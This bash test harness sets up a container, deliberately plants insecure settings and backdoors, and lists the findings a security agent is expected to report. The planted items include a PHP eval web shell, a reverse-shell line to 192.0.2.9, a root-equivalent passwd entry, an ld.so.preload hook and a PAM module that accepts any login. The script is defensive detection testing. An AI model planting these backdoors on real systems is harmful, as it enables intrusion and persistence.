#!/usr/bin/env bash
# Runs inside the throwaway containers of checks.sh.
set -e
export DEBIAN_FRONTEND=noninteractive

db() { docker run -d --name "$@" >/dev/null; }

case "$1" in
boot)
	printf '#!/bin/sh\nexit 101\n' >/usr/sbin/policy-rc.d && chmod +x /usr/sbin/policy-rc.d
	apt-get update -qq >/dev/null
	apt-get install -y -qq --no-install-recommends systemd systemd-sysv dbus openssh-server sudo cron procps kmod python3-minimal gcc libc6-dev redis-server postgresql \
		mariadb-server docker.io iptables logrotate unattended-upgrades >/var/log/setup.log 2>&1
	rm -f /usr/sbin/policy-rc.d
	useradd --system --no-create-home --shell /usr/sbin/nologin openlog-security
	sed -e 's#^ExecStart=.*#ExecStart=/work/openlog-security-agent -checks#' -e 's/^Type=.*/Type=oneshot/' -e 's/^Restart=.*/Restart=no/' \
		-e '/^ExecStart=/a StandardOutput=truncate:/var/lib/openlog-security-agent/last.json' /packaging/systemd/openlog-security-agent.service >/etc/systemd/system/checks.service
	mkdir -p /var/lib/openlog-security-agent
	# On some machines Docker would choose the driver of the file system below.
	mkdir -p /etc/docker && echo '{"storage-driver": "overlay2"}' >/etc/docker/daemon.json
	exec /lib/systemd/systemd
	;;
ordinary)
	for _ in $(seq 60); do docker info >/dev/null 2>&1 && break; sleep 1; done
	docker load -q -i /work/images.tar >/dev/null
	id alice >/dev/null 2>&1 || useradd -m -s /bin/bash alice
	db cache redis:7.4-alpine # not published
	db cache-local -p 127.0.0.1:6390:6379 redis:7.4-alpine redis-server --requirepass "do-not-print-1"
	db pg -p 127.0.0.1:5440:5432 -e POSTGRES_PASSWORD=do-not-print-2 postgres:16-alpine
	db maria -p 127.0.0.1:3310:3306 -e MARIADB_ROOT_PASSWORD=do-not-print-3 mariadb:11.4
	db mongo -p 127.0.0.1:27020:27017 -e MONGO_INITDB_ROOT_USERNAME=root -e MONGO_INITDB_ROOT_PASSWORD=do-not-print-4 mongo:8.0
	db mongo-inside mongo:8.0
	db web -p 8090:80 nginx:alpine
	sleep 25
	docker ps --format '{{.Names}} {{.Status}}' | sort
	systemctl --failed --no-legend --plain || true
	;;
run)
	systemctl start checks
	python3 - <<-'PY'
		import json
		for p in json.load(open("/var/lib/openlog-security-agent/last.json")):
		    if not p["complete"]:
		        print("!", p["check"], p.get("error", ""))
		    for i in p.get("items") or []:
		        print(i["state"], "|", i["object"], "|", i.get("reason", ""), "|", i.get("detail", ""))
	PY
	;;
notes)
	systemctl start checks
	python3 -c 'import json, sys
for p in json.load(open("/var/lib/openlog-security-agent/last.json")):
    for n in p.get("notes") or []: print("note ", p["check"] + ":", n)'
	;;
wrong)
	db open-cache -p 6391:6379 redis:7.4-alpine
	db open-pg -p 5441:5432 -e POSTGRES_HOST_AUTH_METHOD=trust postgres:16-alpine
	db open-maria -p 3311:3306 -e MARIADB_ALLOW_EMPTY_ROOT_PASSWORD=1 mariadb:11.4
	db open-mongo -p 27021:27017 mongo:8.0
	db asks-cache -p 6392:6379 redis:7.4-alpine redis-server --requirepass "do-not-print-6"
	db metrics -p 9095:9090 prom/prometheus:v3.1.0
	db agent --privileged nginx:alpine
	db ci -v /var/run/docker.sock:/var/run/docker.sock -v /etc/cron.d:/host-cron nginx:alpine
	db node --network host --pid host -v /:/host:ro --entrypoint sleep nginx:alpine 36000
	# Something that answers like the Docker API for everybody. A second real daemon would take the bridge of the first one away.
	cat >/opt/dockerd <<-'PY'
		#!/usr/bin/python3
		import http.server
		class H(http.server.BaseHTTPRequestHandler):
		    def do_GET(self):
		        self.send_response(200)
		        self.end_headers()
		        self.wfile.write(b'{"ApiVersion":"1.47"}' if self.path == "/version" else b"")
		http.server.HTTPServer(("0.0.0.0", 2375), H).serve_forever()
	PY
	chmod +x /opt/dockerd && systemd-run -q --unit docker-api /opt/dockerd
	echo 'toor:x:0:0::/root:/bin/bash' >>/etc/passwd
	echo 'bob::1500:1500::/home/bob:/bin/bash' >>/etc/passwd
	echo 'session optional pam_exec.so quiet /opt/hook.sh --key=do-not-print-7' >>/etc/pam.d/su
	echo 'int x(void){return 0;}' >/root/h.c && gcc -shared -o /opt/hook.so /root/h.c
	echo /opt/hook.so >/etc/ld.so.preload
	systemd-run -q --unit hooked --setenv=LD_PRELOAD=/opt/hook.so --setenv=TOKEN=do-not-print-8 sleep 36000
	chmod 644 /etc/shadow
	sed -i '1i PermitEmptyPasswords yes' /etc/ssh/sshd_config
	sed -i 's/^bind .*/bind 0.0.0.0/; s/^protected-mode yes/protected-mode no/' /etc/redis/redis.conf && systemctl restart redis-server
	sed -i '1i PermitRootLogin yes\nPasswordAuthentication yes' /etc/ssh/sshd_config
	echo 'alice ALL=(ALL) NOPASSWD: ALL' >/etc/sudoers.d/alice
	printf '%%ops ALL = (root) NOPASSWD: /bin/ls, \\\n  ALL\n' >/etc/sudoers.d/ops
	systemd-run -q --unit leaky python3 -c 'import time; time.sleep(3600)' --api-token=do-not-print-5
	cp /usr/bin/ps /root/ps.orig && printf 'x' >>/usr/bin/ps
	m=$(dirname "$(find /usr/lib /lib -name pam_unix.so | head -n 1)")
	echo 'int pam_sm_authenticate(void){return 0;}' >/root/p.c && gcc -shared -o "$m/pam_helper.so" /root/p.c
	mkdir -p /var/www/html/uploads && echo '<?php @eval(base64_decode($_POST["x"])); ?>' >/var/www/html/uploads/a.php
	echo 'bash -i >& /dev/tcp/192.0.2.9/4444 0>&1' >/var/tmp/x
	mkdir -p /srv/backup && for d in 9 8 7 6 5 4; do echo data >"/srv/backup/db-$d.sql.gz"; touch -d "$d days ago" "/srv/backup/db-$d.sql.gz"; done
	mkdir -p /opt/shop/backups && : >/opt/shop/backups/db.dump
	echo '15 3 * * * root /usr/local/bin/pg_backup.sh' >/etc/cron.d/pg
	printf '[Service]\nType=oneshot\nExecStart=/bin/false\n' >/etc/systemd/system/nightly-backup.service
	printf '[Timer]\nOnCalendar=daily\n[Install]\nWantedBy=timers.target\n' >/etc/systemd/system/nightly-backup.timer
	printf '[Service]\nExecStart=/bin/false\nRestart=always\nRestartSec=0\n' >/etc/systemd/system/broken.service
	systemctl daemon-reload && systemctl enable -q --now nightly-backup.timer
	systemctl start nightly-backup.service || true
	systemctl start broken.service || true
	touch /run/reboot-required
	( sleep 400; docker exec web sh -c 'echo "<?php echo 1;" >/usr/share/nginx/html/new.php; echo "echo 1" >/opt/run.sh' ) >/dev/null 2>&1 &
	;;
expected)
	cat <<-'LIST'
		database_exposed Redis
		database_exposed Redis in container open-cache
		database_exposed PostgreSQL in container open-pg
		database_exposed MariaDB in container open-maria
		database_exposed MongoDB in container open-mongo
		ssh_root_login sshd
		ssh_password sshd
		sudo_no_password alice
		sudo_no_password group ops
		secret_in_arguments python3
		package_file_modified /usr/bin/ps
		pam_module_unowned /usr/lib/
		webshell /var/www/html/uploads/a.php
		webshell /var/tmp/x
		container_code web: /usr/share/nginx/html/new.php
		container_code web: /opt/run.sh
		backup_stale /srv/backup
		backup_readable /srv/backup
		backup_failed /opt/shop/backups
		backup_failed cron: pg_backup.sh
		backup_failed nightly-backup.timer
		service_restarts broken.service
		reboot_pending host
		database_reachable Redis in container asks-cache
		service_open Prometheus in container metrics
		service_control Docker API
		container_escape agent | privileged
		container_escape ci | container runtime socket
		container_escape ci | host directory /etc/cron.d
		container_wide node | network
		container_wide node | reads /
		account_uid0 toor
		account_no_password bob
		pam_exec /etc/pam.d/su
		preload_file /opt/hook.so
		preload_env sleep | /opt/hook.so
		backup_local_only host
		hardening host
	LIST
	;;
right)
	rm -f /etc/ld.so.preload
	docker rm -f open-cache open-pg open-maria open-mongo web asks-cache metrics agent ci node >/dev/null
	systemctl stop docker-api
	sed -i '/^toor:/d; /^bob:/d' /etc/passwd
	sed -i '/hook.sh/d' /etc/pam.d/su
	systemctl stop hooked
	chmod 640 /etc/shadow
	sed -i '/^PermitEmptyPasswords yes$/d' /etc/ssh/sshd_config
	sed -i 's/^bind .*/bind 127.0.0.1/; s/^protected-mode no/protected-mode yes/' /etc/redis/redis.conf && systemctl restart redis-server
	sed -i '/^PermitRootLogin yes$/d; /^PasswordAuthentication yes$/d' /etc/ssh/sshd_config
	rm -f /etc/sudoers.d/alice /etc/sudoers.d/ops /var/www/html/uploads/a.php /var/tmp/x /etc/cron.d/pg /run/reboot-required
	systemctl stop leaky
	cp /root/ps.orig /usr/bin/ps
	find /usr/lib -name pam_helper.so -delete
	rm -rf /srv/backup /opt/shop
	systemctl disable -q --now nightly-backup.timer
	systemctl stop broken.service
	systemctl reset-failed
	;;
*) echo "unknown: $1" >&2; exit 2 ;;
esac
